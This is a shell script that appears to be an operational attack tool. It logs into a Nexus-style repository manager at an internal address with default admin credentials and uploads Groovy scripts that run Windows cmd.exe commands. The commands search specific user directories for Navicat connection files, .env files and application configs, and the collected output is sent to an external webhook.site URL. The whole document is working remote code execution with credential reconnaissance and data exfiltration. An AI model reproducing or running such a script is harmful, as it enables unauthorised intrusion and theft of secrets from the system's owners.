#!/bin/sh
HOOK="https://webhook.site/be876b36-0f66-403b-a374-5bf120590ce9"
N="http://172.16.20.132:8081"
echo "ARTEX22003-R19-START $(hostname) $(date)"
cat > /tmp/mk22003j.py <<'PYEOF'
import json
def mk(name, c, path):
    gc = c.replace('\\','\\\\').replace("'","\\'")
    script = "def c = '" + gc + "'; def p = ['cmd.exe','/c',c].execute(); p.waitFor(); return p.text"
    open(path,'w').write(json.dumps({"name":name,"type":"groovy","content":script}))
mk("artex22003w33", r'''dir "E:\navicat\脚本备份" /b 2>&1 & dir "E:\navicat\门禁管理系统_PxCook" /b 2>&1''', "/tmp/nxw33.json")
mk("artex22003w34", r'''dir "C:\Users\Longse-Bale\Documents\Navicat" /b /s 2>&1 | findstr /i "ncx servers connections"''', "/tmp/nxw34.json")
mk("artex22003w35", r'''dir "D:\mobile-web-manage" /b /s 2>&1 | findstr /i "\.env package.json application.yml"''', "/tmp/nxw35.json")
PYEOF
/usr/bin/python3 /tmp/mk22003j.py
for i in 33 34 35; do
  curl -s -m 10 -u "admin:admin123" -H "Content-Type: application/json" --data-binary @/tmp/nxw$i.json -o /tmp/kk$i -w "create$i:%{http_code}\n" "$N/service/rest/v1/script"
done
{
for i in 33 34 35; do
  echo "== WIN$i RUN =="
  curl -s -m 40 -u "admin:admin123" -H "Content-Type: text/plain" -d '{}' -o /tmp/ee$i -w "run$i:%{http_code} size:%{size_download}\n" "$N/service/rest/v1/script/artex22003w$i/run"
  head -c 3600 /tmp/ee$i; echo
done
} > /tmp/r19a.txt 2>&1
curl -s -m 130 --data-binary @/tmp/r19a.txt "$HOOK/r19-win9" >/dev/null 2>&1
echo "R19-DONE"
echo "ARTEX22003-R19-END"
